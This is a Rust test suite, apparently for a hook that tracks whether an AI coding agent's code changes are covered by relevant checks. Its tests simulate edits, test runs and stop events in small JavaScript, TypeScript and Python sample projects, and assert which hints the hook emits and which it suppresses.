    let old = "const write = rows => rows.join('|');\nconst read = raw => raw.split('|');\n";
    save(&p, "io.js", old);
    baseline(&p);
    save(&p, "io.js", &old.replacen("'|'", "'/'", 1));
    let text = p.workflow(p.bash("git diff --check")).to_string();
    assert!(
        text.contains("round trip") && text.contains("delimiter"),
        "{text}"
    );
}

#[test]
fn weaker_assertion_on_the_same_result_gets_one_passive_hint() {
    let p = Project::new();
    let path = "lib/flow.test.js";
    let body = |x: &str| {
        format!("import assert from 'node:assert/strict';\nimport test from 'node:test';\ntest('save',()=>{{\nconst rows=load(save(data));\n{x}\n}});\n")
    };
    let old = "assert.deepEqual(rows, [data]);";
    let new = "assert.ok(rows.every(item => item === data));";
    save(&p, path, &body(old));
    baseline(&p);
    save(&p, path, &body(new));
    let event = saved(&p, path, old, new);
    let text = p.workflow(event.clone()).to_string();
    assert!(
        text.contains("empty") && text.contains("flow.test.js:5"),
        "{text}"
    );
    assert!(!text.contains("permissionDecision") && !text.contains("item"));
    assert_eq!(p.workflow(event), json!({}));
}

#[test]
fn retaining_a_nonempty_guard_suppresses_the_passive_hint() {
    let p = Project::new();
    let path = "test/items.test.ts";
    let old = "assert.deepEqual(rows, [data]);";
    let new = "assert.ok(Array.isArray(rows));";
    let body = |x: &str| {
        format!("import assert from 'node:assert/strict';\nconst rows=read(data);\nassert.ok(rows.length>0);\n{x}\n")
    };
    save(&p, path, &body(old));
    baseline(&p);
    save(&p, path, &body(new));
    assert_eq!(p.workflow(saved(&p, path, old, new)), json!({}));
}

fn intent(p: &Project, cmd: &str) -> Value {
    let mut e = p.bash(cmd);
    e["session_id"] = json!("local");
    e["turn_id"] = json!("turn");
    e
}

#[test]
fn gap_follows_the_changed_case_only_at_a_relevant_check() {
    for full in [true, false] {
        let p = Project::new();
        let emit = |v| if full { p.hook(v) } else { p.workflow(v) };
        let old = "export function view(msg) { return null; }";
        let new =
            "export function view(msg) { if (msg.kind === 'pending') return 1; return null; }";
        let f = "src/view.js";
        save(&p, f, old);
        baseline(&p);
        save(&p, f, new);
        let e = saved(&p, f, old, new);
        let cmd = "node --test tests/view.test.js";
        let test =
            "import { view } from '../src/view.js';\nassert.equal(view({kind:'pending'}),1);";
        save(&p, "tests/view.test.js", test);
        assert_eq!(emit(e), json!({}));
        assert_eq!(emit(p.bash(cmd)), json!({}));
        for c in [
            "git status",
            "node --check src/other.js",
            "node --test tests/view.test.js && true",
            "node --test ../test.js",
            "node --test tests/unrelated.test.js",
        ] {
            assert_eq!(emit(intent(&p, c)), json!({}), "{c}");
        }
        for key in ["tool_target_is_remote", "is_subagent", "is_interrupt"] {
            let mut event = intent(&p, cmd);
            event[key] = json!(true);
            assert_eq!(emit(event), json!({}));
        }
        save(&p, f, old);
        assert_eq!(emit(intent(&p, cmd)), json!({}));
        save(&p, f, new);
        let reply = emit(intent(&p, cmd));
        let h = &reply["hookSpecificOutput"];
        let note = h["additionalContext"].as_str().unwrap_or_default();
        assert!(
            note.contains("supplies this case itself")
                && note.contains("planned check")
                && note.contains("src/view.js:1")
                && note.contains("tests/view.test.js:2"),
            "{reply}"
        );
        assert!(!note.contains("pending") && !note.contains("passed"));
        assert!(h.get("permissionDecision").is_none() && h.get("updatedInput").is_none());
        assert_eq!(emit(intent(&p, "node --check src/view.js")), json!({}));
    }
}

#[test]
fn inline_comparison_of_the_changed_field_suppresses_a_gap_and_stop_clears_it() {
    let p = Project::new();
    let f = "src/pair.py";
    let old = "def read(n): return {'left': n, 'right': 0}";
    let new = "def read(n): return {'left': n, 'right': n+1}";
    save(&p, f, new);
    let edit = saved(&p, f, old, new);
    assert_eq!(p.workflow(edit.clone()), json!({}));
    let weak = "python3 -c \"from src.pair import read; assert read(1)['left'] == 1\"";
    let strong = weak.replace("left", "right").replace("== 1", "== 2");
    assert_eq!(p.workflow(intent(&p, &strong)), json!({}));
    assert_eq!(
        p.workflow(
            json!({"hook_event_name":"Stop","cwd":p.root,"session_id":"local","turn_id":"turn"})
        ),
        json!({})
    );
    assert_eq!(p.workflow(intent(&p, weak)), json!({}));
    p.workflow(edit);
    assert!(p
        .workflow(intent(&p, weak))
        .to_string()
        .contains("another field"));
}

#[test]
fn tracked_branch_survives_another_patch_but_not_a_revert_or_a_different_stage() {
    for revert in [false, true] {
        let p = Project::new();
        let file = "src/result.ts";
        let old = "export function show(msg) { return 0; }";
        let new = "export function show(msg) { if (msg.phase === 'open') return 1; return 0; }";
        save(&p, file, old);
        baseline(&p);
        save(&p, file, new);
        assert_eq!(p.workflow(saved(&p, file, old, new)), json!({}));
        let next = if revert {
            old.to_string()
        } else {
            format!("// comment\n{new}")
        };
        save(&p, file, &next);
        let mut event = saved(&p, file, new, &next.replace('\n', "\n+"));
        event["tool_use_id"] = json!("later");
        assert_eq!(p.workflow(event), json!({}));
        git(&p.root, &["add", file]);
        assert_eq!(p.workflow(intent(&p, "git diff --check")), json!({}));
        let r = p.workflow(intent(&p, "git diff --check HEAD"));
        assert_eq!(r.to_string().contains("src/result.ts:2"), !revert, "{r}");
        if revert {
            assert_eq!(p.workflow(intent(&p, "tsc --noEmit")), json!({}));
        }
    }
}

#[test]
fn a_planned_direct_comparison_quiets_weaker_checks_only_for_the_same_revision() {
    let p = Project::new();
    let file = "src/view.js";
    let old = "export function view(x) { return {a:x,b:0}; }";
    let new = "export function view(x) { return {a:x,b:x+1}; }";
    save(&p, file, new);
    p.workflow(saved(&p, file, old, new));
    let test = "import {view} from './view.js';\nassert.equal(view(7).b,8);";
    save(&p, "src/a.test.js", test);
    save(&p, "src/b.test.js", &test.replace(".b,8", ".a,7"));
    let weak = || p.workflow(intent(&p, "node --test src/b.test.js"));
    assert_eq!(
        p.workflow(intent(&p, "node --test src/a.test.js")),
        json!({})
    );
    assert_eq!(weak(), json!({}));
    assert!(p.receipt().is_null());
    save(&p, "src/a.test.js", "// test removed");
    assert!(weak().to_string().contains("another field"));
}

#[test]
fn wrapped_success_uses_stable_sources_and_never_equates_a_suite_with_one_assertion() {
    if Command::new("npm").arg("--version").output().is_err() {
        return;
    }
    let p = Project::new();
    let file = "src/view.js";
    let old = "export function view(x) { return {a:x,b:0}; }";
    let new = "export function view(x) { return {a:x,b:x+1}; }";
    save(&p, file, new);
    save(&p, "package-lock.json", "{}");
    let test="import assert from 'node:assert/strict';\nimport {view} from './view.js';\nassert.equal(view(3).a,3);";
    save(&p, "src/view.test.js", test);
    let run = |script: &str| {
        save(
            &p,
            "package.json",
            &json!({"type":"module","scripts":{"test":script}}).to_string(),
        );
        let mut child = intent(&p, "npm test");
        child["agent_id"] = json!("another");
        assert_eq!(p.workflow(child), json!({}));
        let decision = p.workflow(intent(&p, "npm test"));
        assert!(decision["hookSpecificOutput"]["additionalContext"].is_null());
        let cmd = decision["hookSpecificOutput"]["updatedInput"]["command"]
            .as_str()
            .unwrap();
        let args = cmd.split_once(" run ").unwrap().1;
        let out = p
            .cli()
            .arg("run")
            .args(args.split_ascii_whitespace())
            .env("HOME", p.temp.path())
            .env("npm_config_offline", "true")
            .output()
            .unwrap();
        (out.status.success(), String::from_utf8(out.stdout).unwrap())
    };
    p.workflow(saved(&p, file, old, new));
    let (passed, out) = run("node -e \"process.exit(1)\"");
    assert!(!passed && !out.contains("verification gap"));
    let (passed, out) = run("node -e \"require('node:fs').appendFileSync('src/view.js',' ')\"");
    assert!(passed && !out.contains("verification gap"), "{out}");
    save(&p, file, new);
    let (passed, out) = run("node --test src/view.test.js");
    assert!(
        passed
            && out.contains("command passed")
            && out.contains("nearby src/view.test.js:3")
            && out.contains("another field"),
        "{out}"
    );
    assert!(run("node --test src/view.test.js").1.is_empty());
    p.workflow(
        json!({"hook_event_name":"Stop","cwd":p.root,"session_id":"local","turn_id":"turn"}),
    );
    assert_eq!(p.receipt()["checks"]["test_commands_passed"], 3);
    assert_eq!(p.receipt()["checks"]["static_commands_passed"], 0);
}

#[test]
fn successful_static_check_does_not_establish_a_producer_value() {
    let p = Project::new();
    let source = "src/update.js";
    let old = "export async function update(){const signal=await read();return null;}";
    let new="export async function update(){const signal=await read();if(signal.phase==='deferred')return 2;return null;}";
    save(&p, source, new);
    save(
        &p,
        "package.json",
        r#"{"scripts":{"typecheck":"node --check src/update.js"}}"#,
    );
    save(&p, "package-lock.json", "{}");
    let patch = saved(&p, source, old, new);
    assert_eq!(p.workflow(patch), json!({}));
    let decision = p.workflow(intent(&p, "npm run typecheck"));
    let cmd = decision["hookSpecificOutput"]["updatedInput"]["command"]
        .as_str()
        .unwrap();
    assert!(decision["hookSpecificOutput"]["additionalContext"].is_null());
    if Command::new("npm").arg("--version").output().is_err() {
        return;
    }
    let out = p
        .cli()
        .arg("run")
        .args(cmd.split_once(" run ").unwrap().1.split_ascii_whitespace())
        .env("HOME", p.temp.path())
        .env("npm_config_offline", "true")
        .output()
        .unwrap();
    let text = String::from_utf8(out.stdout).unwrap();
    assert!(
        out.status.success()
            && text.contains("command passed")
            && text.contains("Static checks")
            && !text.contains("deferred"),
        "{text}"
    );
    let dir = fs::read_dir(p.temp.path().join("home/auto-v2"))
        .unwrap()
        .flatten()
        .find(|e| e.path().join("questions-v1.json").is_file())
        .unwrap()
        .path();
    let state = fs::read_to_string(dir.join("questions-v1.json")).unwrap();
    for raw in [
        "deferred",
        "signal",
        "local",
        "phase",
        "async function",
        "npm run",
    ] {
        assert!(!state.contains(raw));
    }
    p.workflow(
        json!({"hook_event_name":"Stop","cwd":p.root,"session_id":"local","turn_id":"turn"}),
    );
    assert_eq!(p.receipt()["checks"]["static_commands_passed"], 1);
    assert_eq!(p.receipt()["checks"]["test_commands_passed"], 0);
    assert_eq!(
        fs::read_to_string(dir.join("questions-v1.json")).unwrap(),
        "[]"
    );
}

#[test]
fn syntax_and_delivery_require_the_same_version_stage_and_turn_without_granting_a_pass() {
    for full in [false, true] {
        let p = Project::new();
        let emit = |v| if full { p.hook(v) } else { p.workflow(v) };
        let file = "src/unit.js";
        let old = "export function measure(n){return {key:n,scale:n*2}}";
        let new = old.replace("*2", "*3");
        save(&p, file, old);
        baseline(&p);
        save(&p, file, &new);
        assert_eq!(emit(saved(&p, file, old, &new)), json!({}));
        let syntax = "node --check src/unit.js";
        let staged = "git diff --check --cached -- src/unit.js";
        let mut other = intent(&p, syntax);
        other["turn_id"] = json!("other");
        assert_eq!(emit(other), json!({}));
        git(&p.root, &["add", file]);
        assert_eq!(emit(intent(&p, staged)), json!({}));
        save(&p, file, &new.replace("*3", "*4"));
        assert_eq!(emit(intent(&p, syntax)), json!({}));
        save(&p, file, &new);
        let out = emit(intent(&p, syntax));
        let body = &out["hookSpecificOutput"];
        let note = body["additionalContext"].as_str().unwrap_or_default();
        assert!(
            note.contains("src/unit.js:1")
                && note.contains("planned check")
                && note.contains("return field"),
            "{out}"
        );
        assert!(!note.contains("scale") && !note.contains("passed"));
        assert!(body.get("permissionDecision").is_none() && body.get("updatedInput").is_none());
        assert_eq!(emit(intent(&p, staged)), json!({}));
        assert!(p.receipt().is_null());
    }
}

#[test]
fn direct_checks_merge_across_multiple_files_but_do_not_credit_an_unselected_neighbour() {
    let p = Project::new();
    let f = "src/metric.js";
    let old = "export function metric(x){return {a:x,b:0,c:0}}";
    let new = "export function metric(x){return {a:x,b:x+1,c:x+2}}";
    save(&p, f, new);
    p.workflow(saved(&p, f, old, new));
    for (name, field, value) in [("one", "b", 2), ("two", "c", 3), ("other", "a", 1)] {
        save(
            &p,
            &format!("src/{name}.test.js"),
            &format!(
                "import {{metric}} from './metric.js';\nassert.equal(metric(1).{field},{value});"
            ),
        );
    }
    let run = |cmd| p.workflow(intent(&p, cmd));
    assert_eq!(
        run("node --test src/one.test.js src/two.test.js"),
        json!({})
    );
    assert_eq!(run("node --test src/other.test.js"), json!({}));
    save(&p, "src/one.test.js", "// no comparison");
    let hint = run("node --test src/other.test.js");
    assert!(hint.to_string().contains("another field"), "{hint}");
    assert!(p.receipt().is_null());
}

#[test]
fn cross_file_comparison_is_specific_to_the_producer_consumer_and_test_snapshots() {
    for change in ["consumer", "test", "reverse"] {
        let p = Project::new();
        let file = "src/sender.ts";
        let old = "export function emit(){return {state:'draft'}}";
        let new = old.replace("draft", "ready");
        save(&p, file, &new);
        let receiver = "export function accept(x){return x.state === 'draft'}";
        save(&p, "src/receiver.ts", receiver);
        let test = "import {emit} from './sender.ts';\nimport {accept} from './receiver.ts';\nconst row=emit();\nconst ok=accept(row);\nassert.equal(ok,false);";
        save(&p, "src/check.test.ts", test);
        save(
            &p,
            "src/basic.test.ts",
            &test.replace("assert.equal(ok,false);", "assert.ok(ok !== null);"),
        );
        p.workflow(saved(&p, file, old, &new));
        let run = |cmd| p.workflow(intent(&p, cmd));
        if change == "reverse" {
            let code="import {emit} from './sender.ts';\nexport function show(){const row=emit();return row.state==='draft'}";
            save(&p, "src/page.ts", code);
            assert_eq!(run("node --check src/receiver.ts"), json!({}));
            let hint = run("node --check src/page.ts");
            assert!(
                hint.to_string()
                    .contains("src/sender.ts:1 · to src/page.ts:2"),
                "{hint}"
            );
            continue;
        }
        assert_eq!(
            run("node --test src/check.test.ts src/basic.test.ts"),
            json!({})
        );
        assert_eq!(run("node --test src/basic.test.ts"), json!({}));
        if change == "consumer" {
            save(&p, "src/receiver.ts", &format!("// changed\n{receiver}"));
        } else {
            save(&p, "src/check.test.ts", "// removed");
        }
        let hint = run("node --test src/basic.test.ts");
        assert!(
            hint.to_string()
                .contains("src/sender.ts:1 · to src/receiver.ts:"),
            "{change} {hint}"
        );
        assert!(p.receipt().is_null());
    }
}

#[test]
fn a_composed_assertion_credits_only_the_same_path_and_revisions() {
    for change in ["revision", "route"] {
        let p = Project::new();
        let file = "src/sender.js";
        let old = "export function emit(){return {state:'draft'}}";
        let new = old.replace("draft", "ready");
        save(&p, file, &new);
        save(
            &p,
            "src/receiver.js",
            "export function accept(x){return x.tag === 'draft'}",
        );
        let map = "export const first=x=>({tag:x.state});export const second=x=>({tag:x.state});";
        save(&p, "src/adapt.js", map);
        let test = "import {emit} from './sender.js';\nimport {accept} from './receiver.js';\nimport {first as convert} from './adapt.js';\nconst ok=accept(convert(emit()));\n";
        let weak = format!("{test}assert.ok(ok !== null);");
        save(
            &p,
            "src/check.test.js",
            &format!("{test}assert.equal(ok,false);"),
        );
        save(&p, "src/basic.test.js", &weak);
        p.workflow(saved(&p, file, old, &new));
        let run = |cmd| p.workflow(intent(&p, cmd));
        assert_eq!(run("node --test src/check.test.js"), json!({}));
        assert_eq!(run("node --test src/basic.test.js"), json!({}));
        if change == "revision" {
            save(&p, "src/adapt.js", &format!("{map}\n"));
        } else {
            save(
                &p,
                "src/basic.test.js",
                &weak.replace("first as", "second as"),
            );
        }
        let hint = run("node --test src/basic.test.js");
        assert!(
            hint.to_string()
                .contains("src/sender.js:1 · to src/receiver.js:1"),
            "{change} {hint}"
        );
        assert!(p.receipt().is_null());
    }
}
